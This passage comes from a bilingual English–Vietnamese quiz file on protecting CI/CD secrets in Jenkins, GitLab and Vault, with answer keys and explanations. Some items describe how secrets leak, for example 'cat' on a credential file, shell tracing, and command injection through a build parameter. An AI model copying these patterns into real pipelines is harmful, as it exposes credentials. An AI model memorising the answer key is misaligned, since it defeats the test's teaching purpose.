              "Move shop-signing to the root store so that every job can find it by its ID|||Chuyển shop-signing lên kho gốc để job nào cũng tìm được theo ID",
              "Change its scope to System so that Jenkins itself hands it to the lint job|||Đổi phạm vi sang System để chính Jenkins trao nó cho job lint",
              "Put it in a new domain of the root store that is reserved for the lint job|||Đặt nó vào một domain mới của kho gốc, dành riêng cho job lint",
              "Remove the signing step from lint and leave the credential where it is|||Bỏ bước ký khỏi job lint và giữ nguyên credential ở chỗ cũ"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "A job looks in its own folder, then in parent folders, never in a sibling folder. /shop/release is not on lint's path, which is exactly the protection you want. Moving it to the root turns the build green and hands the signing key to every job. System scope is the opposite of what it sounds like here: jobs cannot use it. A domain does not restrict access.|||Job tìm ở folder của nó rồi ngược lên các folder cha, không bao giờ sang folder anh em. /shop/release không nằm trên đường của lint, và đó đúng là lớp bảo vệ bạn muốn. Đưa lên gốc thì build xanh nhưng mọi job đều cầm được khoá ký, nên đó là phương án hấp dẫn mà sai. System là phạm vi chỉ dành cho chính Jenkins, job không dùng được. Domain (ngăn trong kho) không phải cơ chế hạn chế quyền."
          },
          {
            "question": "Inside withCredentials([file(credentialsId: 'app-env', variable: 'ENV_FILE')]) a debugging step runs sh 'cat \"$ENV_FILE\"'. The file holds API_KEY=… . What should you expect in the build log?|||Bên trong withCredentials([file(credentialsId: 'app-env', variable: 'ENV_FILE')]), một bước gỡ lỗi chạy sh 'cat \"$ENV_FILE\"'. Tệp chứa dòng API_KEY=… . Bạn sẽ thấy gì trong log build?",
            "options": [
              "The key in clear text: the path is masked, the contents are not|||Khoá hiện nguyên văn: che đường dẫn, không che nội dung",
              "Only ****, because everything that comes from a secret file is masked|||Chỉ thấy ****, vì mọi thứ lấy ra từ secret file đều được che",
              "A permission error, because a secret file cannot be read by a shell step|||Lỗi không có quyền, vì bước shell không đọc được secret file",
              "Only the temporary path, because cat on a binding prints the variable value|||Chỉ thấy đường dẫn tạm, vì cat một binding sẽ in giá trị của biến"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "With a file binding, the variable holds the path of a temporary file. The path is what gets masked; cat opens the file and prints its contents. The **** answer is tempting because string secrets do show as ****, but the lines inside a file are not in the mask list. Use test -s or count lines instead.|||Với binding kiểu file, biến giữ đường dẫn tới tệp tạm. Thứ được che là đường dẫn đó; còn cat mở tệp và in nội dung. Phương án **** dễ chọn vì secret dạng chuỗi đúng là hiện ****, nhưng các dòng bên trong tệp không nằm trong danh sách che. Muốn kiểm tệp, dùng test -s hoặc đếm số dòng."
          },
          {
            "question": "Inside a withCredentials block a step is sh \"echo deploying ${params.NOTE}\". NOTE is typed by whoever clicks Build. A reviewer says: \"There is no secret in this line, so double quotes are fine.\" Your best reply?|||Trong một khối withCredentials có bước sh \"echo deploying ${params.NOTE}\". NOTE là ô do người bấm Build tự gõ. Người review nói: \"Dòng này không có bí mật nào, nháy kép được.\" Bạn đáp sao cho đúng nhất?",
            "options": [
              "Agreed, since Jenkins stops any interpolated string that could run a command|||Đồng ý, vì Jenkins chặn mọi chuỗi nội suy có thể chạy thêm lệnh khác",
              "Agreed, as long as set +x comes first so that the typed text is not traced|||Đồng ý, miễn là đặt set +x ở đầu để chữ người ta gõ không bị in vết",
              "No: typed text becomes shell code beside the secret; use '…' with \"$NOTE\"|||Không: chữ gõ vào thành lệnh, cạnh bí mật; dùng '…' với \"$NOTE\"",
              "No, but masking protects the secret even if the typed text runs a command|||Không, nhưng bộ che vẫn giữ được bí mật dù chữ gõ vào có chạy lệnh"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "Groovy pastes NOTE into the script before the shell reads it, so a ; starts a second command (command injection). That command runs where the secret variables are. Single quotes let the shell read NOTE as data. set +x is tempting but only stops tracing; it changes nothing about what gets executed. The interpolation warning concerns bound credentials, not this parameter.|||Groovy dán NOTE vào script trước khi shell đọc, nên dấu ; mở ra một lệnh thứ hai (command injection, chèn lệnh). Lệnh đó chạy đúng nơi đang có biến bí mật. Nháy đơn để shell đọc NOTE như dữ liệu. set +x dễ bị chọn nhầm, nhưng nó chỉ tắt in vết, không đổi việc cái gì được thực thi. Cảnh báo nội suy của Jenkins dành cho credential đã gắn, không dành cho tham số này."
          },
          {
            "question": "A single-quoted sh step has two lines, . \"$ENV_FILE\" then ./migrate.sh, and no #! line. The log shows \"+ . ****\" followed by \"++ DB_PASSWORD=Tr0…\". Nothing calls echo. Why, and what stops this leak?|||Một bước sh nháy đơn có hai dòng, . \"$ENV_FILE\" rồi ./migrate.sh, không có dòng #!. Log hiện \"+ . ****\" rồi \"++ DB_PASSWORD=Tr0…\". Không có lệnh echo nào. Vì sao, và làm gì để chặn chỗ lộ này?",
            "options": [
              "Groovy inserted the file into the script; switch the quotes to double ones|||Groovy đã chèn tệp vào script; đổi sang nháy kép",
              "The masking plugin failed to start; reinstall it and run the build again|||Plugin che log không khởi động; cài lại rồi build lại",
              "The file is world-readable; run chmod 600 on it before reading it|||Tệp ai cũng đọc được; chạy chmod 600 trước khi đọc nó",
              "sh traces commands by default; put set +x before the file is loaded|||Bước sh mặc định in vết từng lệnh; đặt set +x trước khi nạp tệp"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "Without a #! line the sh step runs the script with -xe, so every assignment made while sourcing the file is printed. Only the path is masked. set +x before the first line that touches the secret stops it. Because the password is already in a log, it must also be changed. chmod is tempting, but file permissions do not decide what the shell prints.|||Không có dòng #! thì step sh chạy script với cờ -xe, nên mỗi phép gán diễn ra khi nạp tệp đều bị in. Chỉ đường dẫn được che. Đặt set +x trước dòng đầu tiên đụng bí mật thì hết. Vì mật khẩu đã vào log nên còn phải đổi nó. chmod nghe có lý, nhưng quyền tệp không quyết định shell in ra cái gì."
          },
          {
            "question": "A Vault role for production checks bound_audiences and only project_id in bound_claims. The job's rules limit it to main. A developer pushes branch thu, removes the rules, keeps id_tokens with the same aud, and a runner picks the job up. What happens at Vault login?|||Vai trò (role) production trong Vault kiểm bound_audiences, còn bound_claims chỉ có project_id. Job có rules giới hạn ở nhánh main. Một lập trình viên đẩy nhánh thu, bỏ rules, giữ id_tokens với đúng aud, và có runner (máy chạy job) nhận. Khi job đăng nhập Vault thì sao?",
            "options": [
              "It succeeds; the role must also pin ref_protected and ref|||Vào được; vai trò phải ghim thêm ref_protected và ref",
              "It fails, as GitLab signs ID tokens only on protected branches|||Bị từ chối, vì GitLab chỉ ký ID token cho nhánh được bảo vệ",
              "It fails, as Vault reads the rules from the file on main|||Bị từ chối, vì Vault đọc rules trong tệp ở nhánh main",
              "It fails, as a token from another branch has a bad signature|||Bị từ chối, vì token xin từ nhánh khác sẽ bị sai chữ ký"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "The signature is valid, aud matches and project_id matches, so nothing tells Vault to refuse. rules only decides whether GitLab creates the job, and whoever pushes a branch can edit it. The real barrier is in the role, where the person pushing code cannot reach: pin ref_protected and ref. Believing that unprotected branches get no token is the tempting mistake.|||Chữ ký đúng, aud khớp, project_id khớp, nên không có gì bảo Vault từ chối. rules chỉ quyết định GitLab có tạo job hay không, và người đẩy nhánh sửa được nó. Hàng rào thật nằm ở vai trò, nơi người đẩy mã không với tới: ghim ref_protected và ref. Tưởng rằng nhánh không được bảo vệ thì không có token là chỗ nhầm dễ gặp."
          },
          {
            "question": "withVault logs in with an AppRole credential stored in Jenkins. The role was created with secret_id_ttl=720h and token_ttl=20m. The stored secret_id was issued 31 days ago; today every build fails at Vault login, and nothing else changed. Best action?|||withVault đăng nhập bằng một credential AppRole cất trong Jenkins. Vai trò được tạo với secret_id_ttl=720h và token_ttl=20m. secret_id đang cất được cấp 31 ngày trước; hôm nay build nào cũng hỏng ở bước đăng nhập Vault, ngoài ra không có gì đổi. Làm gì đúng nhất?",
            "options": [
              "Raise token_ttl to 720h so that the Vault token lasts as long as the secret_id|||Tăng token_ttl lên 720h để token Vault sống bằng secret_id",
              "Rerun the builds with retry(5) until Vault accepts the stored secret_id|||Bọc retry(5) và chạy lại tới khi Vault chịu nhận secret_id đang cất",
              "Issue a new secret_id, update the credential, and set a reminder before expiry|||Cấp secret_id mới, cập nhật credential, và đặt lời nhắc trước hạn",
              "Paste the database password into Jenkins and remove Vault from the pipeline|||Dán mật khẩu cơ sở dữ liệu vào Jenkins và gỡ Vault khỏi pipeline"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "720 hours is 30 days, so the stored secret_id has expired. Each build logs in with that same stored value, so it must be reissued, with an owner and a reminder. token_ttl is the tempting mix-up: it is the life of the token you get after a successful login, and login is what is failing here.|||720 giờ là 30 ngày, nên secret_id đang cất đã hết hạn. Build nào cũng đăng nhập bằng đúng giá trị đó, nên phải cấp lại, có người phụ trách và lời nhắc. token_ttl là chỗ dễ lẫn: đó là thời sống của token nhận được SAU khi đăng nhập thành công, mà ở đây chính việc đăng nhập đang hỏng."
          },
          {
            "question": "A production deploy token appeared in a build log. You have told the owner. There is no sign of abuse yet, and the issuer allows two live tokens. Which order closes the leak without turning the pipeline red?|||Token deploy production hiện trong log một build. Bạn đã báo người phụ trách. Chưa thấy dấu hiệu bị lợi dụng, và nơi cấp cho phép hai token cùng sống. Thứ tự nào bịt được chỗ lộ mà pipeline không đỏ?",
            "options": [
              "Delete the log, remove the token from Git, plan a new token for next week|||Xoá log, gỡ token khỏi Git, lên lịch cấp token mới vào tuần sau",
              "New token, update credential, revoke old, check usage, clean up|||Cấp mới, sửa credential, thu hồi cũ, kiểm nhật ký, dọn dẹp",
              "Revoke old, delete the log, then create a new token and update Jenkins|||Thu hồi cũ, xoá log, rồi mới tạo token mới và sửa Jenkins",
              "New token, update credential, delete the log, let the old one expire|||Cấp mới, sửa credential, xoá log, để token cũ tự hết hạn"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "Create the new token and put it in the same credential ID first, so builds keep working; then revoke the old one at the issuer, check whether it was used, and clean copies. The last option is tempting because everything looks tidy, but the old token still works for whoever copied it. If abuse is suspected, revoke first and accept a red pipeline.|||Tạo token mới và đưa vào đúng ID credential cũ trước, để build vẫn chạy; rồi thu hồi cái cũ ở nơi cấp, kiểm xem nó đã bị dùng chưa, và dọn các bản sao. Phương án cuối trông gọn gàng nên dễ chọn, nhưng token cũ vẫn dùng được với ai đã chép nó. Nếu nghi đang bị lợi dụng thì thu hồi trước, chấp nhận pipeline đỏ."
          }
        ]
      },
    },
  ],
};
